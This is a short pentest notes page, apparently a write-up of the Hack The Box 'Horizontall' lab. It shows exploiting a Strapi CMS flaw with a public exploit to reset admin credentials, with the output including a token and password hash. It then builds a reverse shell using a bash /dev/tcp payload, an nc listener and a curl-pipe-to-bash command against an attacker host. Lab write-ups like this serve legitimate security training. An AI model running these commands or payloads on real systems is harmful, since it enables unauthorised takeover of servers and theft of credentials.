---
description: >-
  Strapi CMS RCE exploitation, admin credential recovery, password hash extraction, and reverse shell notes.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Strapi

### Strapi CMS RCE Exploitation

Search for a Strapi vulnerability with **searchsploit**:

```
searchsploit -m multiple/webapps/50239.py
```

<figure><img src="../.gitbook/assets/{35D7BA0B-9172-4F74-B29D-74CA16E134E7}.png" alt=""><figcaption></figcaption></figure>

We use l'exploit :

```bash
python3 50239.py http://api-prod.horet.horizontall.htb
```

<figure><img src="../.gitbook/assets/{53021833-6E72-4A79-A8E6-2F19495ACFBD}.png" alt=""><figcaption></figcaption></figure>

This provides administrator credentials.

{% code overflow="wrap" %}
```javascript
[+] Your email is: admin@horizontall.htb
[+] Your new credentials are: admin:SuperStrongPassword1 
[+] Your authenticated JSON Web Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MywiaXNBZG1pbiI6dHJ1ZSwiaWF0IjoxNzQwNjk2NzU1LCJleHAiOjE3NDMyODg3NTV9.WMksWcYjinav1IGH6KHOU0tleELdaY2Wmy2-WufxGm0
```
{% endcode %}

<figure><img src="../.gitbook/assets/{8742055F-D2C6-4EB1-93AC-AB361FE38CD5}.png" alt=""><figcaption></figcaption></figure>

Recover the password hash for the newly created user:

* admin
* $2a$10$y5rS5PnHngnev02rnXIpF.a26DYsqCeSvPrLkKU1Go1Wp4.LTUhj6

<figure><img src="../.gitbook/assets/{50627C1F-1605-4281-B461-EB4F33924607}.png" alt=""><figcaption></figcaption></figure>

### Getting a Reverse Shell

Create an **index.html** file containing a reverse shell payload:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.75/443 0>&1
```

Start a web server:

```bash
python3 -m http.server 8080
```

Open a listener:

```bash
nc -nlvp 443
```

Then execute the payload on the target:

```bash
curl http://10.10.14.75:8080 | bash
```

<figure><img src="../.gitbook/assets/image (686).png" alt=""><figcaption></figcaption></figure>
